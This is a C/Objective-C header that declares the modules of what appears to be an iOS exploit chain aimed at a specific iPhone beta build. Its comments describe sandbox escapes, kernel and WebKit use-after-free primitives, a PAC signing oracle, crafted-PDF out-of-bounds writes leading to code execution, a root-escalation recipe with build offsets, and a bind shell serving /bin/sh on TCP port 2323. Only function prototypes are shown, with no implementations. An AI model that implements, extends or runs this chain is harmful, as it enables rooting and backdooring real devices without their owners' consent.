#import <Foundation/Foundation.h>

#ifndef MODULES_H
#define MODULES_H

#ifdef __cplusplus
extern "C" {
#endif

// ---- container / sandbox --------------------------------------------------
NSString *ModWorseQuery(void);      // PUBLIC worse_query container escape
NSString *ModBlSbx(void);           // PUBLIC bl_sbx (write as uid 501)
NSString *ModSandboxEscape(void);  // PROVEN bad_query escape
NSString *ModRootFiles(void);       // PROVEN root-owned file reads

// ---- kernel / credential surface (each is a step to uid 0) ----------------
NSString *ModTaskForPid(void);      // task port of root processes -> their R/W
NSString *ModTaskVmRW(void);        // mach_vm R/W primitives
NSString *ModSetuidScan(void);      // setuid-root binaries reachable
NSString *ModIOKitReachable(void);  // IOKit user clients the app can open

// ---- daemon pivot surface -------------------------------------------------
NSString *ModMachLookupSweep(void); // privileged Mach services answering
NSString *ModContainerPivot(void);  // writable daemon paths

// ---- JSC / WebKit chain ---------------------------------------------------
NSString *ModWebKitUAF(void);       // PROVEN addrof + fakeobj
NSString *ModJscStructScan(void);    // structure ID -> in-object R/W
NSString *ModDyldOracle(void);      // PROVEN dyld PAC signing oracle

// ---- measured / kernel-diff findings --------------------------------------
NSString *ModKernelPosture(void);
NSString *ModIOHID(void);
NSString *ModIOSurface(void);
NSString *ModAVE2(void);
NSString *ModGPU(void);
NSString *ModIOSkywalk(void);
NSString *ModND6(void);
NSString *ModHFS(void);
NSString *ModCoreDevice(void);

// ---- the last mile (unpatched app->root bugs on this build) ----------------
NSString *ModCoreServices20615(void);
NSString *ModCoreServices20617(void);
NSString *ModKernelRoot(void);
NSString *ModLibxpc20667(void);
NSString *ModCfprefsdPivot(void);
NSString *ModGestaltPoison(void);
NSString *ModWriteToSymlinked(void);

// ---- cross-file implementations (RootPaths.m / RootPaths2.m) ---------------
NSString *ModDaemonPivotWrite(void);
NSString *ModJscFakeRW(void);
NSString *ModIosurfaceRootSelectors(void);
NSString *ModGpuCarrier(void);


// ---- top public kernel attack surfaces (measured, never fired) -----------
NSString *ModAppleJPEGDriver(void);
NSString *ModAppleM2ScalerCSC(void);
NSString *ModAppleKeyStore(void);
NSString *ModIOTimeSyncReach(void);
NSString *RunKernelPath(NSString *name);

NSString *ModJscScribbleRW(void);

NSString *ModUnifiedPrimitives(void);

NSString *ModKernelSelectorSweep(void);
NSString *ModAppGroupDiag(void);
NSString *ModCGShadingOOB(void);   // CoreGraphics Type-5 shading OOB write (CVE-2026-112611)
NSString *ModCVE86950(void);       // ImageIO PDF thumbnail heap OOB write (CVE-2026-86950)
NSString *ModMediaRemoteDD(void);  // CVE-2026-43723: mediaremoted path traversal -> root write
NSString *ModShading5Force(void);  // CVE-2026-112611: mmap-force aimed write (public V545 recipe)
NSString *ModIsurfUAF(void);       // CVE-2026-112477: IOSurfaceRootUserClient registry UAF (kernel)
NSString *ModIsurfUAF2(void);      // phase 2: the user-client lifetime UAF the device panic proved - reclaim groom
NSString *ModIsurfUAF3(void);      // phase 4: the IOSurface deref control (far = app mapping + 8)
// ---- "Тихий шёлк" stage 3/4/5 for iPhone 15 Plus / 27.0 beta 3 (24A5380h) ----
NSString *ModAveRace(void);        // CVE-2026-84607 AVE2 eEncType race (LIVE on this build)
NSString *ModRootPatch(void);      // uid-0 recipe with 24A5380h offsets
NSString *ModShellD(void);         // system terminal on TCP:2323 (/bin/sh per connection)
NSString *ModQuickLookCrasher(void); // hand the proven Type-5 crasher to the SYSTEM QuickLook
NSString *ModQuickLookShareSheet(void); // same crasher via the share sheet (QuickLookUIExtension preview)
NSString *ModAimViaQuickLook(void);  // aimed Type-5 write, rendered by QuickLookUIExtension

// Shading5Force.m PDF builders (no longer static so the aim module can reuse them)
int write_pdf(const char *path, uint64_t bits, int nout);
int write_pdf4(const char *path, uint64_t mantissa, int nout, int vpr, int rows);
NSString *ModShading5RCE(void);   // 112611 RCE chain: aimed write -> CFData length -> arbitrary R/W
// dispatchers
NSString *RunModule(NSString *name);
NSString *RunRootPath(NSString *name);

#ifdef __cplusplus
}
#endif
#endif
